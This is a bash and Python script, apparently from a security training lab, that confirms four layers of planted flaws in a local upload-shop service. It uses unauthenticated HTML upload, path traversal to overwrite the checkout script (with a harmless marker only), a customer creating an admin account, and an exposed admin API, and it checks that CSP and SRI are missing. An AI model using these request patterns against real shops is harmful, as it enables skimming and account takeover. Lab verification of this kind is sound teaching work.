#!/usr/bin/env bash
# main（脆弱性のある構成）で4つの層の問題が実際に起きることを確かめる。
# 1件でも期待と違えば終了コード 1 で止まる。最後に ALL VULNERABILITY REPRODUCTION CHECKS PASSED を出す。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21840}"
DIRECT_PORT="${LAB_DIRECT_PORT:-21841}"
export LAB_BASE="http://127.0.0.1:${PORT}"
export LAB_DIRECT_BASE="http://127.0.0.1:${DIRECT_PORT}"
# 実行のたびに変える目印（前回の残りを今回の成功と数えないため）
RUN_ID="$(python3 -c 'import secrets; print(secrets.token_hex(4))')"
export RUN_ID

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT
export PYTHONPATH="$TMP_DIR"

cat > "$TMP_DIR/labhttp.py" <<'PY'
import json, os, subprocess, sys, urllib.error, urllib.request

BASE = os.environ["LAB_BASE"]
RUN_ID = os.environ["RUN_ID"]


def fail(msg):
    print(f"FAIL: {msg}", file=sys.stderr)
    sys.exit(1)


def req(method, url, token=None, data=None, headers=None, timeout=5):
    r = urllib.request.Request(url, data=data, method=method)
    if token:
        r.add_header("Authorization", f"Bearer {token}")
    for k, v in (headers or {}).items():
        r.add_header(k, v)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, {k.lower(): v for k, v in resp.headers.items()}, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, {k.lower(): v for k, v in e.headers.items()}, e.read()


def as_json(body, label):
    try:
        return json.loads(body.decode("utf-8"))
    except Exception:
        fail(f"{label}: response is not JSON: {body[:200]!r}")


def psql(sql):
    p = subprocess.run(
        ["docker", "compose", "exec", "-T", "db", "psql", "-U", "postgres", "-d", "lab_shop",
         "-v", "ON_ERROR_STOP=1", "-t", "-A", "-c", sql],
        capture_output=True, text=True, timeout=60,
    )
    if p.returncode != 0:
        fail(f"psql failed (rc={p.returncode}): {p.stderr.strip()[:300]}")
    return p.stdout.strip()
PY

echo "=== [0] Waiting for service readiness (${LAB_BASE}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${LAB_BASE}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-upload-shop-lab" and isinstance(d.get("accounts_seeded"), int) and d["accounts_seeded"]>=5 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-upload-shop-lab did not become ready on ${LAB_BASE} (another service on this port?)" >&2
  exit 1
fi

echo "=== [1] Code layer: unauthenticated upload of active content and path traversal into the webroot ==="
python3 - <<'PY'
import urllib.parse
from labhttp import BASE, RUN_ID, fail, req, as_json

# 1-a) 認証なしで HTML を送ると、同じ出どころのページとして配信される
name = f"lab_{RUN_ID}.html"
html = f"<!doctype html><p>uploaded page {RUN_ID}</p><script>/* {RUN_ID} */</script>".encode()
st, _, body = req("POST", f"{BASE}/api/uploads?filename={urllib.parse.quote(name)}", data=html)
if st != 200:
    fail(f"expected unauthenticated HTML upload to be accepted (200), got {st} {body[:200]!r}")
st, hdr, body = req("GET", f"{BASE}/uploads/{name}")
if st != 200 or not hdr.get("content-type", "").startswith("text/html") or RUN_ID.encode() not in body:
    fail(f"expected uploaded HTML to be served as text/html, got {st} {hdr.get('content-type')}")
print(f"REPRODUCED [1-a]: unauthenticated upload '{name}' is served from the webroot as {hdr.get('content-type')}.")

# 1-b) ファイル名の ../ で決済画面のスクリプトを置き換えられる（送信処理は入れず、目印だけを足す）
st, _, original = req("GET", f"{BASE}/assets/checkout.js")
if st != 200 or b"LAB_CHECKOUT_ASSET" not in original:
    fail(f"expected original checkout.js, got {st}")
replaced = original + f"\n/* lab skimmer demo {RUN_ID}: 教材の目印だけ。入力値は送信しない */\nwindow.__labSkimmerDemo = \"{RUN_ID}\";\n".encode()
st, _, body = req("POST", f"{BASE}/api/uploads?filename={urllib.parse.quote('../assets/checkout.js', safe='')}", data=replaced)
if st != 200:
    fail(f"expected traversal upload to be accepted (200), got {st} {body[:200]!r}")
st, _, after = req("GET", f"{BASE}/assets/checkout.js")
if st != 200 or f"window.__labSkimmerDemo = \"{RUN_ID}\"".encode() not in after:
    fail("expected /assets/checkout.js to contain the uploaded marker")
st, _, page = req("GET", f"{BASE}/checkout")
if st != 200 or b'src="/assets/checkout.js"' not in page:
    fail("expected /checkout to load /assets/checkout.js")
print("REPRODUCED [1-b]: filename '../assets/checkout.js' replaced the script loaded by the checkout page.")
PY

echo "=== [2] Privilege layer: customer can create an admin; admin without a creation record works ==="
python3 - <<'PY'
import json
from labhttp import BASE, RUN_ID, fail, req, as_json, psql

login = f"lab_x_{RUN_ID}"
payload = json.dumps({"login_id": login, "display_name": "x", "role": "admin"}).encode()
st, _, body = req("POST", f"{BASE}/admin/api/accounts", token="tok_customer_yamada", data=payload,
                  headers={"Content-Type": "application/json"})
if st != 201:
    fail(f"expected customer token to create an admin (201), got {st} {body[:200]!r}")
new_token = as_json(body, "create").get("token", "")
st, _, body = req("GET", f"{BASE}/admin/api/orders", token=new_token)
if st != 200 or "090-0000-0033" not in body.decode():
    fail(f"expected the new admin to read all orders, got {st}")
events = psql(f"SELECT count(*) FROM admin_account_events WHERE login_id = '{login}';")
if events != "0":
    fail(f"expected no creation record for {login}, got {events}")
print(f"REPRODUCED [2-a]: customer 'yamada_taro' created admin '{login}' (creation records: {events}) and it read all orders.")

st, _, body = req("GET", f"{BASE}/admin/api/orders", token="tok_customer_hanako")
if st != 200 or "090-0000-0011" not in body.decode():
    fail(f"expected customer token to read admin orders, got {st}")
st, _, body = req("GET", f"{BASE}/admin/api/orders", token="tok_ops_temp")
if st != 200 or "090-0000-0011" not in body.decode():
    fail(f"expected unregistered admin 'lab_ops_temp' to read orders, got {st}")
print("REPRODUCED [2-b]: customer token and unregistered admin 'lab_ops_temp' both read all orders.")
PY

echo "=== [3] Configuration layer: admin API on the public entrance and direct app port ==="
python3 - <<'PY'
import json, os, urllib.error, urllib.request
from labhttp import BASE, fail, req

st, _, body = req("GET", f"{BASE}/admin/api/orders", token="tok_owner_alpha")
if st != 200 or "090-0000-0022" not in body.decode():
    fail(f"expected admin API to be reachable through the public entrance, got {st}")
direct = os.environ["LAB_DIRECT_BASE"]
try:
    with urllib.request.urlopen(f"{direct}/ready", timeout=3) as r:
        d = json.loads(r.read().decode())
except Exception as e:
    fail(f"expected direct app port to answer, got {type(e).__name__}: {e}")
if d.get("service") != "jusnity-upload-shop-lab":
    fail(f"direct port answered with another service: {d}")
print(f"REPRODUCED [3]: /admin/api/orders is served on the public entrance and the app answers directly on {direct}.")
PY

echo "=== [4] Operations layer: no CSP / SRI on checkout and no file baseline to detect the replaced script ==="
python3 - <<'PY'
from labhttp import BASE, RUN_ID, fail, req, as_json

st, hdr, page = req("GET", f"{BASE}/checkout")
if st != 200:
    fail(f"expected /checkout 200, got {st}")
if "content-security-policy" in hdr:
    fail(f"expected no Content-Security-Policy on main, got {hdr['content-security-policy']}")
if b"integrity=" in page:
    fail("expected no Subresource Integrity attribute on main")
st, _, body = req("GET", f"{BASE}/admin/api/integrity", token="tok_owner_alpha")
d = as_json(body, "integrity")
if st != 200 or d.get("status") == "ok" or d.get("status") == "tampered":
    fail(f"expected integrity check to be unconfigured on main, got {st} {d}")
st, _, js = req("GET", f"{BASE}/assets/checkout.js")
if f"__labSkimmerDemo = \"{RUN_ID}\"".encode() not in js:
    fail("expected the replaced checkout.js to still be served")
print(f"REPRODUCED [4]: checkout has no CSP/SRI, and the integrity check reports '{d.get('status')}' while the replaced script is served.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
